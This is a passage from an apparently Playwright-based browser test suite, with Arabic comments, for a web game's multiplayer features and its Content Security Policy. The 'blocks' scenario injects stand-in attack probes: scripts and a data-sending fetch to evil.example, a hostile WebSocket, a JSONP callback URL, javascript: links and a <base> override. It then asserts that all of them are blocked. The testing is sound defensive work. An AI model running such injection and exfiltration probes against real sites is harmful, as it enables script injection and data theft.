    const outCard = await byUid[outUid].evaluate(() => document.body.innerText.includes('خرجت من المباراة') || document.body.innerText.includes('نفد وقتك'));
    r.ok(outCard, 'الخارج يرى بطاقة خروجه');
    // v41.1 (فحصك 2026-12-28): اختار "تابع المشاهدة" — لا توهّج ولا مؤشر يد فوق الخطوط، ومن يلعب ما زال يراهما
    const po = byUid[outUid], pn = byUid[uidOf(nextSeat)];
    await po.evaluate(() => [...document.querySelectorAll('#out-card button')].find(b => b.textContent.includes('المشاهدة'))?.click());
    const over = async (p) => { await p.evaluate(() => { document.querySelectorAll('.power-tut-overlay .ptc-btn').forEach(b => b.click()); document.querySelector('canvas').scrollIntoView({ block: 'center' }); });
      // الخط العلوي الأيمن (نافذة الإنجاز تغطي أسفل اللوحة)
      const box = await (await p.$('canvas')).boundingBox(), x = box.x + box.width * 0.69, y = box.y + box.height * 0.12;
      const light = async () => { const b64 = (await p.screenshot({ clip: { x: x - 20, y: y - 3, width: 40, height: 6 } })).toString('base64');
        return p.evaluate(async (d) => { const im = new Image(); im.src = 'data:image/png;base64,' + d; await im.decode(); const c = document.createElement('canvas'); c.width = im.width; c.height = im.height; const g = c.getContext('2d'); g.drawImage(im, 0, 0);
          const q = g.getImageData(0, 0, im.width, im.height).data; let t = 0; for (let k = 0; k < q.length; k += 4) t += q[k] + q[k + 1] + q[k + 2]; return Math.round(t / (q.length / 4)); }, b64); };
      await p.mouse.move(box.x + box.width * 0.6, box.y + box.height * 0.3); await sleep(300); const before = await light();
      await p.mouse.move(x - 1, y); await p.mouse.move(x, y); await sleep(400);
      const cur = await p.evaluate(() => document.querySelector('canvas').style.cursor), up = (await light()) - before;
      await p.mouse.move(5, 5); return { cur, up }; };
    const hOut = await over(po), hIn = await over(pn);
    r.ok(!(await po.$('#out-card')) && Math.abs(hOut.up) < 25 && hOut.cur !== 'pointer', `الخارج يشاهد: لا توهّج تحت المؤشر (${JSON.stringify(hOut)})`);
    r.ok(hIn.up > 60 && hIn.cur === 'pointer', `ومن يلعب: التوهّج كما هو (${JSON.stringify(hIn)})`);
    // الباقيان يكملان: خط من كلٍّ منهما
    const pages = Object.fromEntries([1, 2, 3].map(n => [n, byUid[uidOf(n)]]));
    const seq = []; for (let i = 0; i < 2; i++) { seq.push(Number(room().clock.currentPlayer)); if (!await playOne(room, pages)) { r.ok(false, `حركة بعد الخروج لم تصل (المقعد ${seq.at(-1)})`); break; } await sleep(500); }
    r.ok(same2(seq.sort(), rest) , `ولعب الباقيان بالتناوب (${seq})`);
    await settleNoViolations(r, pa, A.log, 'أحمد');
  } finally { await C.close(); await B.close(); await A.close(); }
});

// ── v41.1 (فحصك 2026-12-27): بحث جماعي عشوائي يكتمل — صاحب الغرفة كان يدور في حلقة: يمسح ختم التجميع، فيرى المجموعة بلا ختم
// فيكتبه، فيرى اللوحة مكتملة فيمسحه... (كتابات Firebase تصل محلياً في اللحظة نفسها) حتى "Maximum call stack size exceeded" ──
scenario('online-random-full', async () => {
  for (const want of [3, 4]) {
    const r = suite(`v41.1 متصفح: لعب عشوائي ${want} لاعبين يكتمل — بلا خطأ في الـconsole، والمباراة تبدأ مرة، وكتابات معدودة`);
    const uids = ['userA', 'userB', 'userC', 'userD'].slice(0, want), ctx = [];
    for (const u of uids) ctx.push(await makeContext(browser, { uid: u, ...(ctx.length ? { shared: ctx[0].rtdb } : {}) }));
    const rtdb = ctx[0].rtdb, pages = [];
    try {
      const names = ['أحمد', 'باسل', 'كريم', 'دانا'];
      let writes = 0; const on = rtdb.onMsg.bind(rtdb);
      rtdb.onMsg = (c, m) => { const a = m?.d?.a; if (a === 'p' || a === 'm') writes++; return on(c, m); };
      for (let i = 0; i < want; i++) {
        const p = await ctx[i].context.newPage(); pages.push(p);
        await guestLogin(p, ctx[i].log); await spy(p);
        await p.evaluate(() => { const c = [...document.querySelectorAll('.chip')].find(x => x.textContent.trim() === '3×3'); c && c.click(); });
        await p.evaluate(() => [...document.querySelectorAll('#mode-cards .mode-card')].find(c => c.textContent.includes('أونلاين'))?.click());
        await p.waitForSelector('#player-name-input', { state: 'visible', timeout: 8000 });
        await p.fill('#player-name-input', names[i]);
        await p.click('#random-match-btn');
        await p.waitForSelector('#random-count-chips .chip', { state: 'visible', timeout: 8000 });
        if (i === want - 1) writes = 0;
        await p.evaluate((n) => [...document.querySelectorAll('#random-count-chips .chip')].find(c => c.textContent.includes(String(n)))?.click(), want);
        await p.click('#random-search-start');
        await sleep(1500);
      }
      for (const p of pages) await p.waitForSelector('canvas', { state: 'visible', timeout: 15000 }).catch(() => {});
      const rooms = Object.values(rtdb.root?.rooms || {}), rm = rooms[0] || {};
      r.ok(rooms.length === 1 && rm.status === 'playing' && Object.keys(rm.players || {}).length === want && rm.waitStartedAt == null && rm.approval == null, `بدأت المباراة بـ${want} (${JSON.stringify({ n: rooms.length, st: rm.status, w: rm.waitStartedAt })})`);
      const boards = await Promise.all(pages.map(p => p.evaluate(() => { const c = document.querySelector('canvas'); return !!c && c.getBoundingClientRect().width > 0; })));
      r.ok(boards.every(Boolean), `اللوحة ظهرت عند الجميع (${boards})`);
      const sp = await Promise.all(pages.map(spied));
      const starts = sp.reduce((n, s) => n + (s.startMultiGame || []).length, 0), stamps = sp.reduce((n, s) => n + (s.markWaitStart || []).length, 0), clears = sp.reduce((n, s) => n + (s.clearRoundState || []).length, 0);
      r.ok(starts === 1 && clears <= 3 && stamps <= 2, `بدء واحد بلا تكرار: بدء ${starts}، ختم ${stamps}، مسح ${clears}، كتابات ${writes}`);
      const errs = ctx.flatMap(c => c.log.pageErrors);
      r.ok(errs.length === 0, `بلا أخطاء (${errs.length}: ${String(errs[0] || '').slice(0, 90)})`);
    } finally { for (const c of ctx.reverse()) await c.close(); }
  }
});

scenario('online-random-owner-frozen', async () => {
  for (const want of [3]) {
    const r = suite('v41.1 متصفح: غرفة عشوائية اكتملت وصاحبها لا يبدؤها (هاتفه مقفل) — يبدؤها المقعد التالي بعد ثوانٍ، مرة واحدة');
    const uids = ['userA', 'userB', 'userC', 'userD'].slice(0, want), ctx = [];
    for (const u of uids) ctx.push(await makeContext(browser, { uid: u, ...(ctx.length ? { shared: ctx[0].rtdb } : {}) }));
    const rtdb = ctx[0].rtdb, pages = [];
    try {
      const names = ['أحمد', 'باسل', 'كريم', 'دانا'];
      let writes = 0; const on = rtdb.onMsg.bind(rtdb);
      rtdb.onMsg = (c, m) => { const a = m?.d?.a; if (a === 'p' || a === 'm') writes++; return on(c, m); };
      for (let i = 0; i < want; i++) {
        const p = await ctx[i].context.newPage(); pages.push(p);
        await guestLogin(p, ctx[i].log); await spy(p);
        if (i === 0) await p.evaluate(async () => { const v = new URL(document.querySelector('script[type=module]').src).searchParams.get('v'); (await import('/jazma/js/firebase.js?v=' + v)).onlineManager.startMultiGame = async () => {}; });
        await p.evaluate(() => { const c = [...document.querySelectorAll('.chip')].find(x => x.textContent.trim() === '3×3'); c && c.click(); });
        await p.evaluate(() => [...document.querySelectorAll('#mode-cards .mode-card')].find(c => c.textContent.includes('أونلاين'))?.click());
        await p.waitForSelector('#player-name-input', { state: 'visible', timeout: 8000 });
        await p.fill('#player-name-input', names[i]);
        await p.click('#random-match-btn');
        await p.waitForSelector('#random-count-chips .chip', { state: 'visible', timeout: 8000 });
        if (i === want - 1) writes = 0;
        await p.evaluate((n) => [...document.querySelectorAll('#random-count-chips .chip')].find(c => c.textContent.includes(String(n)))?.click(), want);
        await p.click('#random-search-start');
        await sleep(1500);
      }
      for (const p of pages) await p.waitForSelector('canvas', { state: 'visible', timeout: 15000 }).catch(() => {});
      const rooms = Object.values(rtdb.root?.rooms || {}), rm = rooms[0] || {};
      r.ok(rooms.length === 1 && rm.status === 'playing' && Object.keys(rm.players || {}).length === want && rm.waitStartedAt == null && rm.approval == null, `بدأت المباراة بـ${want} (${JSON.stringify({ n: rooms.length, st: rm.status, w: rm.waitStartedAt })})`);
      const boards = await Promise.all(pages.map(p => p.evaluate(() => { const c = document.querySelector('canvas'); return !!c && c.getBoundingClientRect().width > 0; })));
      r.ok(boards.every(Boolean), `اللوحة ظهرت عند الجميع (${boards})`);
      const sp = await Promise.all(pages.map(spied));
      const starts = sp.reduce((n, s) => n + (s.startMultiGame || []).length, 0), stamps = sp.reduce((n, s) => n + (s.markWaitStart || []).length, 0), clears = sp.reduce((n, s) => n + (s.clearRoundState || []).length, 0);
      r.ok(starts >= 1 && starts <= 2 && Object.keys(rm.startedWith || {}).length === want, `بدأها غيره (${starts} طلب، ${JSON.stringify(rm.startedWith)})`);
      const errs = ctx.flatMap(c => c.log.pageErrors);
      r.ok(errs.length === 0, `بلا أخطاء (${errs.length}: ${String(errs[0] || '').slice(0, 90)})`);
    } finally { for (const c of ctx.reverse()) await c.close(); }
  }
});

scenario('online-room', async () => {
  const r = suite('3.3د متصفح: غرفة أونلاين (إنشاء بكود 8 خانات فوق القاعدة الوهمية) — بلا مخالفة');
  const { context, rtdb, log, close } = await makeContext(browser);
  const page = await context.newPage();
  await guestLogin(page, log);
  await page.evaluate(() => [...document.querySelectorAll('#mode-cards .mode-card')].find(c => c.textContent.includes('أونلاين'))?.click());
  await page.waitForSelector('#player-name-input', { state: 'visible', timeout: 8000 });
  await page.fill('#player-name-input', 'حسن');
  await page.click('#create-room-btn');
  await page.waitForFunction(() => /^[A-Z0-9]{4}-[A-Z0-9]{4}$/.test(document.getElementById('room-code-display')?.textContent.trim() || ''), null, { timeout: 12000 }).catch(() => {});
  const code = await page.evaluate(() => document.getElementById('room-code-display')?.textContent.trim());
  r.ok(/^[A-Z0-9]{4}-[A-Z0-9]{4}$/.test(code || ''), `الكود معروض (${code})`);
  const k = (code || '').replace('-', '');
  r.ok(rtdb.root && rtdb.root.rooms && rtdb.root.rooms[k] && rtdb.root.roomAge && rtdb.root.roomAge[k], 'الغرفة وعمرها في القاعدة');
  await settleNoViolations(r, page, log, 'الغرفة');
  await close();
});

scenario('google-popup', async () => {
  const r = suite('3.3د متصفح: زر Google — gapi من apis.google.com، وإطار الحساب من firebaseapp.com، ونافذة تسجيل الدخول — كلها تسمحها السياسة');
  const { context, log, close } = await makeContext(browser);
  const page = await context.newPage();
  await page.goto(APP);
  await page.waitForSelector('#google-signin-btn', { state: 'visible', timeout: 20000 });
  const popupP = context.waitForEvent('page', { timeout: 15000 }).catch(() => null);
  await page.click('#google-signin-btn');
  const popup = await popupP;
  await sleep(1200);
  r.ok(log.gapi.some(u => u.startsWith('https://apis.google.com/js/api.js?onload=')), `مكتبة gapi طُلبت (${log.gapi.length})`);
  r.ok(log.gapi.some(u => u.includes('/_/scs/abc-static/')), 'وملحقها من apis.google.com');
  r.ok(log.frames.some(u => u.startsWith('https://jazma-e17c5.firebaseapp.com/__/auth/iframe')), `إطار الحساب حُمِّل (${log.frames.map(u => u.split('?')[0]).join(', ')})`);
  const fr = await page.evaluate(() => { const f = document.querySelector('iframe[src*="/__/auth/iframe"]'); if (!f) return null; const b = f.getBoundingClientRect(); return [Math.round(b.width), Math.round(b.height), Math.round(b.top), f.getAttribute('aria-hidden')]; });
  r.ok(fr && fr[0] <= 2 && fr[1] <= 2 && fr[2] < 0, `الإطار مخفي (${JSON.stringify(fr)})`);
  r.ok(popup && popup.url().startsWith('https://jazma-e17c5.firebaseapp.com/__/auth/handler'), `نافذة Google فُتحت (${popup && popup.url().split('?')[0]})`);
  // احتياط التنسيق: إطار بلا تنسيق مضمّن (إن منعته السياسة عند gapi الحقيقي) يبقى مخفياً بقاعدة style.css
  const fb = await page.evaluate(() => new Promise(res => { const f = document.createElement('iframe'); f.src = 'https://jazma-e17c5.firebaseapp.com/__/auth/iframe?probe=1'; document.body.appendChild(f);
    setTimeout(() => { const b = f.getBoundingClientRect(); res([Math.round(b.width), Math.round(b.height), Math.round(b.top)]); f.remove(); }, 300); }));
  r.ok(fb[0] === 1 && fb[1] === 1 && fb[2] < 0, `إطار الحساب بلا تنسيق مضمّن مخفي بقاعدة css (${JSON.stringify(fb)})`);
  if (popup) await popup.close();
  await page.waitForFunction(() => { const e = document.getElementById('auth-error'); return e && !e.classList.contains('hidden') && e.textContent.trim(); }, null, { timeout: 15000 }).catch(() => {});
  const err = await page.evaluate(() => document.getElementById('auth-error')?.textContent.trim());
  if (VERBOSE) console.log('popup err:', err);
  await settleNoViolations(r, page, log, 'زر Google');
  r.ok(log.external.length === 0, `لا طلب لمضيف خارجي غير مزيَّف: ${log.external.slice(0, 5).join(' | ')}`);
  await close();
});

scenario('websocket-only', async () => {
  const r = suite('3.3د متصفح: القاعدة عبر WebSocket وحده — بعد فشل سابق لا ينتقل Firebase لـlong-polling (سكربتات من *.firebaseio.com)، ويعيد المحاولة بـWebSocket');
  // (أ) أثر فشل سابق محفوظ (كإغلاق المتصفح للاتصال حين ينام التبويب): كان يبدأ بـlong-polling — الآن WebSocket مباشرة ويعمل
  {
    const { context, rtdb, log, close } = await makeContext(browser, { initLocalStorage: { 'firebase:previous_websocket_failure': 'true' } });
    const page = await context.newPage();
    await guestLogin(page, log);
    await sleep(800);
    r.ok(log.ws.length >= 1 && log.lp.length === 0, `بعد فشل سابق: WebSocket (${log.ws.length}) بلا long-polling (${log.lp.length})`);
    r.ok(rtdb.root && rtdb.root.profiles && rtdb.root.profiles.userA, 'والدخول اكتمل عبره (ملف الضيف في القاعدة)');
    await settleNoViolations(r, page, log, 'بعد فشل سابق');
    await close();
  }
  // (ب) WebSocket ممنوع كلياً (شبكة مغلقة): يعيد المحاولة بـWebSocket ولا يحمّل سكربتات — الثمن الموثّق
  {
    const { context, log, close } = await makeContext(browser, { ws: 'fail', initLocalStorage: { 'firebase:previous_websocket_failure': 'true' } });
    const page = await context.newPage();
    await page.goto(APP);
    await page.waitForSelector('#guest-btn', { state: 'visible', timeout: 20000 });
    await page.click('#guest-btn');
    for (let i = 0; i < 40 && log.ws.length < 2; i++) await sleep(250);
    await sleep(1500);
    r.ok(log.ws.length >= 2 && log.lp.length === 0, `WebSocket ممنوع: إعادة محاولة (${log.ws.length}) بلا long-polling (${log.lp.join(' | ')})`);
    await settleNoViolations(r, page, log, 'WebSocket ممنوع');
    await close();
  }
});

for (const [dev, label] of [['Pixel 7', 'Android'], ['iPhone 13', 'iPhone']]) scenario('mobile-' + label, async () => {
  const r = suite(`3.3د متصفح: الجوال (${label}) — Firebase يجهّز نافذة Google عند فتح الصفحة (gapi وإطار الحساب)، بلا مخالفة`);
  const { context, log, close } = await makeContext(browser, { device: devices[dev] });
  const page = await context.newPage();
  await page.goto(APP);
  await page.waitForSelector('#guest-btn', { state: 'visible', timeout: 20000 });
  for (let i = 0; i < 40 && !log.frames.length; i++) await sleep(250);
  r.ok(log.gapi.some(u => u.startsWith('https://apis.google.com/js/api.js')) && log.frames.some(u => u.includes('/__/auth/iframe')),
    `عند الفتح: gapi (${log.gapi.length}) وإطار الحساب (${log.frames.length})`);
  const fr = await page.evaluate(() => { const f = document.querySelector('iframe[src*="/__/auth/iframe"]'); if (!f) return null; const b = f.getBoundingClientRect(); return [Math.round(b.width), Math.round(b.height), Math.round(b.top)]; });
  r.ok(fr && fr[0] <= 2 && fr[1] <= 2 && fr[2] < 0, `والإطار مخفي (${JSON.stringify(fr)})`);
  await guestLoginFromHere(page, log);
  r.ok(await page.evaluate(() => !!document.querySelector('canvas') || document.querySelectorAll('#mode-cards .mode-card').length > 0), 'دخول الضيف على الجوال');
  await settleNoViolations(r, page, log, label);
  await close();
});

scenario('frame-guard', async () => {
  const r = suite('3.3د متصفح: اللعبة داخل إطار في صفحة موقع آخر تُخفى (بديل frame-ancestors الذي لا يعمل في meta)');
  const { context, log, close } = await makeContext(browser);
  const page = await context.newPage();
  await page.goto(`${OTHER}/evil.html`);
  const fr = page.frames().find(f => f.url().startsWith(APP)) || await (async () => { for (let i = 0; i < 40; i++) { await sleep(250); const f = page.frames().find(x => x.url().startsWith(APP)); if (f) return f; } return null; })();
  r.ok(!!fr, 'الصفحة الغريبة حمّلت اللعبة في إطار');
  if (fr) {
    await fr.waitForFunction(() => document.documentElement.hidden === true, null, { timeout: 15000 }).catch(() => {});
    const st = await fr.evaluate(() => ({ hidden: document.documentElement.hidden, disp: getComputedStyle(document.documentElement).display }));
    r.ok(st.hidden === true && st.disp === 'none', `اللعبة في الإطار مخفية (${JSON.stringify(st)})`);
  }
  const top = await context.newPage(); await top.goto(APP); await top.waitForSelector('#guest-btn', { state: 'visible', timeout: 20000 });
  r.ok(await top.evaluate(() => document.documentElement.hidden === false && getComputedStyle(document.documentElement).display !== 'none'), 'وفتحها مباشرة ظاهر');
  await close();
});

scenario('service-worker', async () => {
  const r = suite('3.3د متصفح: service worker يُسجَّل ويتحكّم بالصفحة، وفتحها من خلاله بالسياسة نفسها بلا مخالفة');
  const { context, log, close } = await makeContext(browser, { sw: 'allow' });
  const page = await context.newPage();
  await page.goto(APP);
  await page.waitForSelector('#guest-btn', { state: 'visible', timeout: 20000 });
  const sw = await page.evaluate(() => Promise.race([navigator.serviceWorker.ready.then(r => r.active && r.active.scriptURL), new Promise(r => setTimeout(() => r(null), 8000))]));
  r.ok(sw && sw.endsWith('/jazma/service-worker.js'), `service worker فعّال (${sw})`);
  await page.reload();
  await page.waitForSelector('#guest-btn', { state: 'visible', timeout: 20000 });
  const ctl = await page.evaluate(() => ({ c: !!navigator.serviceWorker.controller, pixi: window.PIXI && PIXI.VERSION }));
  r.ok(ctl.c && ctl.pixi === '8.1.0', `الصفحة تحت تحكّمه وpixi يُحمَّل من خلاله (${JSON.stringify(ctl)})`);
  await settleNoViolations(r, page, log, 'service worker');
  await close();
});

scenario('blocks', async () => {
  const r = suite('3.3د متصفح: Chromium يمنع فعلاً — سكربت مضمّن أو غريب، eval، صورة/اتصال/إطار غريب، style="…"، <style>، <base>، عامل blob:');
  const { context, log, close } = await makeContext(browser);
  const page = await context.newPage();
  await page.goto(APP);
  await page.waitForSelector('#guest-btn', { state: 'visible', timeout: 20000 });
  await sleep(500);
  await page.evaluate(() => { window.__csp = []; });
  const out = await page.evaluate(async () => {
    const res = {}, wait = ms => new Promise(r => setTimeout(r, ms));
    const load = (el) => new Promise(r => { el.onload = () => r('load'); el.onerror = () => r('error'); setTimeout(() => r('timeout'), 1500); });
    const s = document.createElement('script'); s.textContent = 'window.__inline = 1;'; document.body.appendChild(s); res.inline = window.__inline === 1 ? 'ran' : 'blocked';
    // eval من شيفرة الصفحة نفسها (ملف من الموقع) — تقييم أدوات المطوّر (page.evaluate) معفى من فحص eval في Chromium
    { const x = document.createElement('script'); x.src = '/jazma/__csp_probe__/codegen.js'; const p = load(x); document.body.appendChild(x); await p; await wait(150);
      Object.assign(res, window.__codegen || { eval: 'no-probe' }); }
    for (const [k, u] of [['evilScript', 'https://evil.example/x.js'], ['gstaticOther', 'https://www.gstatic.com/other/x.js'], ['cdn', 'https://cdn.jsdelivr.net/npm/pixi.js@8.1.0/dist/pixi.min.js'],
      ['fbJsonp', 'https://evil-default-rtdb.firebaseio.com/x.json?callback=alert'], ['gapiClient', 'https://apis.google.com/js/client.js?onload=x'],
      ['fbOldSdk', 'https://www.gstatic.com/firebasejs/9.0.0/firebase-app.js']]) {
      const x = document.createElement('script'); x.src = u; const p = load(x); document.body.appendChild(x); res[k] = await p; }
    const img = new Image(); const pi = load(img); img.src = 'https://evil.example/p.png'; res.img = await pi;
    const img2 = new Image(); const pi2 = load(img2); img2.src = 'https://lh3.googleusercontent.com/a/photo=s96'; res.googlePhoto = await pi2;
    try { await fetch('https://evil.example/collect'); res.fetch = 'sent'; } catch (e) { res.fetch = e.name; }
    try { await fetch('https://storage.googleapis.com/bucket/x'); res.fetchGcs = 'sent'; } catch (e) { res.fetchGcs = e.name; }
    try { const w = new WebSocket('wss://evil.example/ws'); res.ws = await new Promise(r => { w.onerror = () => r('error'); w.onopen = () => r('open'); setTimeout(() => r('timeout'), 1500); }); } catch (e) { res.ws = e.name; }
    const d = document.createElement('div'); d.setAttribute('style', 'color: rgb(1, 2, 3)'); document.body.appendChild(d); res.styleAttr = getComputedStyle(d).color;
    const d2 = document.createElement('div'); d2.innerHTML = '<span style="color: rgb(1, 2, 3)">x</span>'; document.body.appendChild(d2); res.innerStyle = getComputedStyle(d2.firstChild).color;
    const st = document.createElement('style'); st.textContent = '#csp-probe{color: rgb(1, 2, 3)}'; document.head.appendChild(st);
    const d3 = document.createElement('div'); d3.id = 'csp-probe'; document.body.appendChild(d3); res.styleEl = getComputedStyle(d3).color;
    const d4 = document.createElement('div'); d4.style.color = 'rgb(1, 2, 3)'; d4.style.cssText += ';width: 7px'; document.body.appendChild(d4); res.cssom = getComputedStyle(d4).color + ' ' + getComputedStyle(d4).width;
    const f = document.createElement('iframe'); f.src = 'https://evil.example/'; document.body.appendChild(f);
    const fl = document.createElement('iframe'); fl.src = 'https://s-x.firebaseio.com/.lp?dframe=t'; document.body.appendChild(fl);
    // object من الموقع نفسه: object-src 'none' يمنعه (لو سقط التوجيه لسمحه default-src 'self')
    const ob = document.createElement('object'); ob.data = '/jazma/images/google.svg'; ob.type = 'image/svg+xml'; document.body.appendChild(ob);
    // ما لا توجيه خاصاً له يرجع إلى default-src: prefetch لموقع غريب
    const pf = document.createElement('link'); pf.rel = 'prefetch'; pf.href = 'https://evil.example/prefetch.js'; document.head.appendChild(pf);
    const fj = document.createElement('iframe'); fj.src = 'javascript:parent.__jsurl=1'; document.body.appendChild(fj);
    const b = document.createElement('base'); b.href = 'https://evil.example/'; document.head.appendChild(b); res.base = document.baseURI.startsWith('https://evil.example') ? 'changed' : 'kept';
    try { const w = new Worker(URL.createObjectURL(new Blob(['postMessage(1)'], { type: 'text/javascript' }))); res.blobWorker = await new Promise(r => { w.onmessage = () => r('ran'); w.onerror = () => r('error'); setTimeout(() => r('timeout'), 1500); }); } catch (e) { res.blobWorker = e.name; }
    const a = document.createElement('a'); a.href = 'javascript:window.__href=1'; document.body.appendChild(a); a.click();
    await wait(800);
    res.jsurl = window.__jsurl === 1 || window.__href === 1 ? 'ran' : 'blocked';
    return res;
  });
  const v = await violations(page);
  const dirs = v.map(x => x.d + ' ' + x.u);
  const has = (d, u) => v.some(x => x.d === d && (u === undefined || x.u.startsWith(u)));
  r.ok(out.inline === 'blocked' && has('script-src-elem', 'inline'), `سكربت مضمّن ممنوع (${out.inline})`);
  r.ok(out.eval === 'EvalError' && out.fn === 'EvalError' && out.strTimeout === 'blocked' && has('script-src', 'eval'), `eval وnew Function وsetTimeout بنص ممنوعة (${out.eval}/${out.fn}/${out.strTimeout})`);
  r.ok(out.evilScript === 'error' && out.gstaticOther === 'error' && out.cdn === 'error' && has('script-src-elem', 'https://evil.example') && has('script-src-elem', 'https://www.gstatic.com/other'),
    `سكربت من موقع غريب، وجزء آخر من gstatic، وpixi من jsdelivr — ممنوعة (${out.evilScript}/${out.gstaticOther}/${out.cdn})`);
  r.ok(has('script-src-elem', 'https://evil-default-rtdb.firebaseio.com') && has('script-src-elem', 'https://apis.google.com/js/client.js') && has('script-src-elem', 'https://www.gstatic.com/firebasejs/9.0.0'),
    `سكربت من قاعدة Firebase غريبة (?callback=)، وأداة أخرى من apis.google.com، ونسخة Firebase أخرى — ممنوعة (${out.fbJsonp}/${out.gapiClient}/${out.fbOldSdk})`);
  r.ok(has('frame-src', 'https://s-x.firebaseio.com'), 'إطار من خادم قاعدة Firebase ممنوع (long-polling مُطفأ)');
  r.ok(has('object-src', 'http://127.0.0.1'), 'object ولو من الموقع نفسه ممنوع (object-src none)');
  r.ok(v.some(x => (x.d === 'default-src' || x.d === 'prefetch-src') && x.u.startsWith('https://evil.example/prefetch')), `ما يرجع لـdefault-src (prefetch) من موقع غريب ممنوع (${dirs.filter(d => /prefetch/.test(d)).join(',') || 'لا مخالفة'})`);
  r.ok(out.img === 'error' && has('img-src', 'https://evil.example') && out.googlePhoto === 'load', `صورة غريبة ممنوعة، وصورة حساب Google مسموحة (${out.img}/${out.googlePhoto})`);
  r.ok(out.fetch === 'TypeError' && out.fetchGcs === 'TypeError' && has('connect-src', 'https://evil.example') && has('connect-src', 'https://storage.googleapis.com'),
    `إرسال بيانات لموقع غريب (ولو googleapis آخر) ممنوع (${out.fetch}/${out.fetchGcs})`);
  r.ok(has('connect-src', 'wss://evil.example'), `WebSocket غريب ممنوع (${out.ws})`);
  r.ok(out.styleAttr !== 'rgb(1, 2, 3)' && out.innerStyle !== 'rgb(1, 2, 3)' && out.styleEl !== 'rgb(1, 2, 3)' && has('style-src-attr') && has('style-src-elem'),
    `style="…" و<style> لا تُطبَّق (${out.styleAttr}/${out.innerStyle}/${out.styleEl})`);
  r.ok(out.cssom === 'rgb(1, 2, 3) 7px', `التنسيق من JS (element.style) مسموح — ما تستعمله اللعبة (${out.cssom})`);
  r.ok(has('frame-src', 'https://evil.example'), 'إطار من موقع غريب ممنوع');
  r.ok(out.jsurl === 'blocked', `روابط javascript: لا تعمل (${out.jsurl})`);
  r.ok(out.base === 'kept' && has('base-uri'), `<base> لا يغيّر عنوان الصفحة (${out.base})`);
  r.ok(out.blobWorker !== 'ran' && has('worker-src', 'blob'), `عامل من blob: ممنوع (${out.blobWorker})`);
  r.ok(log.external.filter(u => /evil\.example|storage\.googleapis|cdn\.jsdelivr|gstatic\.com\/other/.test(u)).length === 0,
    `لا طلب ممنوع وصل للشبكة: ${log.external.join(' | ')}`);
  if (VERBOSE) console.log(out, dirs);
  await close();
});

for (const [name, fn] of SCEN) {
  if (ONLY && !name.includes(ONLY)) continue;
  const t0 = Date.now();
  try { await fn(); } catch (e) { const r = suite(`3.3د متصفح: ${name}`); r.ok(false, 'خطأ: ' + String(e && e.stack || e).split('\n').slice(0, 3).join(' | ')); }
  if (VERBOSE) console.log(`  (${name}: ${Date.now() - t0}ms)`);
}
await browser.close(); files.close(); other.close(); wsTls.close(); fs.rmSync(CERT_DIR, { recursive: true, force: true });
console.log('\n🛡️ CSP في Chromium الحقيقي (3.3د)');
for (const r of results) {
  console.log(`${r.fail ? '❌' : '✅'} ${r.title} — ${r.pass}/${r.pass + r.fail}`);
  r.notes.forEach(n => console.log('     ' + n));
  if (r.fail) failed++;
}
console.log(failed ? `\n❌ فشل ${failed}` : '\n✅ كل فحوص CSP في المتصفح نجحت');
process.exit(failed ? 1 : 0);
